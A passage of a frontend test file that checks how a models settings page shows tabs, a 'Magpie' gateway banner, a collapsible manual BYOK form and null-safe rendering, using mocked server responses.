    ).toBeInTheDocument();
    expect(
      screen.queryByRole("button", { name: "Go to local models" }),
    ).toBeNull();

    // Switching to Agent runtimes tab reveals honest Go to local models button.
    fireEvent.click(screen.getByRole("tab", { name: "Agent runtimes" }));
    expect(
      await screen.findByRole("button", { name: "Go to local models" }),
    ).toBeInTheDocument();

    // Restoring while Magpie is offline unmounts the banner, preserves feedback,
    // and restores the classic 3-tab layout (Local model / Subscription / BYOK).
    fireEvent.click(
      screen.getByRole("button", { name: "Restore previous setup" }),
    );
    expect(
      await screen.findByText("Restored your previous model setup."),
    ).toBeInTheDocument();
    expect(
      document.querySelector('[data-gateway-placement="banner"]'),
    ).toBeNull();
    expect(screen.getAllByRole("tab").map((tab) => tab.textContent)).toEqual([
      "Local model",
      "Subscription",
      "BYOK",
    ]);
  });

  it("hides redundant BYOK tab when Magpie is active with no saved BYOK, labels active source as Magpie, and keeps manual BYOK reachable on demand", async () => {
    const runtime = createTestTeamHubRuntime();
    const view = macView();
    const template = runtime.seed.localComputers[0]!;
    runtime.seed.localComputers = [
      {
        ...template,
        computer_id: view.computer.computer_id,
        display_name: view.computer.display_name,
        runtimes: [
          {
            models: [
              {
                id: "auto/deepseek-v4.1-flash",
                is_default: true,
                label: "auto/deepseek-v4.1-flash",
              },
            ],
            status: "ready",
            type: "claude",
            version: "2.1.337",
          },
          {
            models: [
              { id: "gemini-4-neon", is_default: true, label: "Gemini 4 Neon" },
            ],
            status: "ready",
            type: "antigravity",
            version: "1.5.27",
          },
        ],
        status: "online",
      },
    ];
    runtime.server
      .on("GET", localModelsPath, () => view)
      .on("POST", localModelsPath, ({ params }) =>
        Response.json(
          { action: "refresh", computer_id: params.computerId },
          { status: 202 },
        ),
      )
      .on("GET", modelSourcePath, () => ({
        computer_id: view.computer.computer_id,
        online: true,
        status: {
          byok: { configured: false, key_saved: false },
          direct_pi: true,
          mode: "subscription",
          runtime: "claude",
          runtime_model: "auto/deepseek-v4.1-flash",
        },
        viewer_is_owner: true,
      }))
      .on("GET", gatewayPath, () =>
        makeGatewayView(
          {
            enabled: true,
            model_count: 14,
            taken_over_runtimes: ["claude", "codex", "opencode", "pi"],
          },
          { computer_id: view.computer.computer_id },
        ),
      );

    const queryClient = new QueryClient({
      defaultOptions: {
        mutations: { retry: false },
        queries: { retry: false },
      },
    });
    const router = createMemoryRouter(
      [{ element: <ModelsPage />, path: "/t/:tenantId/settings/models" }],
      {
        initialEntries: [
          `/t/${tenantId}/settings/models?computer=${view.computer.computer_id}`,
        ],
      },
    );
    render(
      <QueryClientProvider client={queryClient}>
        <TeamHubRuntimeProvider runtime={runtime}>
          <Suspense fallback={null}>
            <RouterProvider router={router} />
          </Suspense>
        </TeamHubRuntimeProvider>
      </QueryClientProvider>,
    );

    expect(
      await screen.findByText("Magpie active · 14 chat models"),
    ).toBeInTheDocument();

    // Only Local model + Agent runtimes tabs appear by default (no redundant BYOK tab).
    const tabs = screen.getAllByRole("tab");
    expect(tabs.map((tab) => tab.textContent)).toEqual([
      "Local model",
      "Agent runtimes",
    ]);
    expect(screen.getByText("Active: Magpie · Claude Code")).toBeVisible();

    // Quiet footer entry lets advanced users reach manual Pi BYOK on demand.
    fireEvent.click(screen.getByRole("button", { name: "Manual BYOK (Pi)" }));
    expect(
      await screen.findByRole("tab", { name: "BYOK (Pi only)" }),
    ).toBeVisible();
    expect(
      screen.getByText(
        /Only configure manual BYOK here if you want Pi to bypass Magpie/u,
      ),
    ).toBeVisible();
    // Manual 3-field form stays collapsed until explicitly expanded.
    expect(screen.queryByLabelText("API URL")).toBeNull();
    fireEvent.click(
      screen.getByRole("button", {
        name: "Or configure a single endpoint manually",
      }),
    );
    expect(await screen.findByLabelText("API URL")).toBeVisible();
  });

  it("keeps manual BYOK collapsed with a Magpie-ready hint when Magpie is detected ready above", async () => {
    renderModelsPage(
      makeGatewayView(
        { enabled: false, model_count: 9 },
        { computer_id: macView().computer.computer_id },
      ),
    );

    expect(
      await screen.findByText("Magpie detected · 9 chat models"),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole("tab", { name: "BYOK" }));
    expect(
      await screen.findByText(
        /Magpie is ready above\. Enable Magpie takeover/u,
      ),
    ).toBeVisible();
    expect(screen.queryByLabelText("API URL")).toBeNull();
  });

  it("keeps MagpieGatewayCard mounted in its offline state when GET /local-gateway returns online:false without status", async () => {
    renderModelsPage({
      computer_id: macView().computer.computer_id,
      online: false,
      viewer_is_owner: true,
    });

    fireEvent.click(await screen.findByRole("tab", { name: "BYOK" }));
    expect(await screen.findByText("Computer is offline")).toBeInTheDocument();
  });

  it("renders MagpieGatewayCard safely when status.probe is null or tenant agents/availability contain null nested objects (#720)", async () => {
    const runtime = createTestTeamHubRuntime();
    runtime.server
      .on("GET", "/v0/tenants/{tenantId}/agents", () => ({
        items: [
          {
            actor: null,
            runtime: null,
          },
          {
            actor: { display_name: "Broken Runtime Agent", id: "actor-1" },
            runtime: null,
          },
          {
            actor: null,
            runtime: {
              model: "claude-sonnet-4-6",
              placement: {
                computer_id: computerId,
                runtime_type: "claude",
                type: "local",
              },
            },
          },
        ],
      }))
      .on("GET", "/v0/tenants/{tenantId}/agent-availability", () => ({
        items: [
          { actor_id: "actor-1", availability: null },
          { actor_id: null, availability: { active_task_count: 2 } },
        ],
      }));

    renderCard({
      runtime,
      view: makeGatewayView({
        capabilities: null as never,
        enabled: false,
        install: null as never,
        probe: null as never,
        taken_over_runtimes: null as never,
      }),
    });

    expect(
      await screen.findByText("Magpie is installed but not running"),
    ).toBeVisible();
  });
});
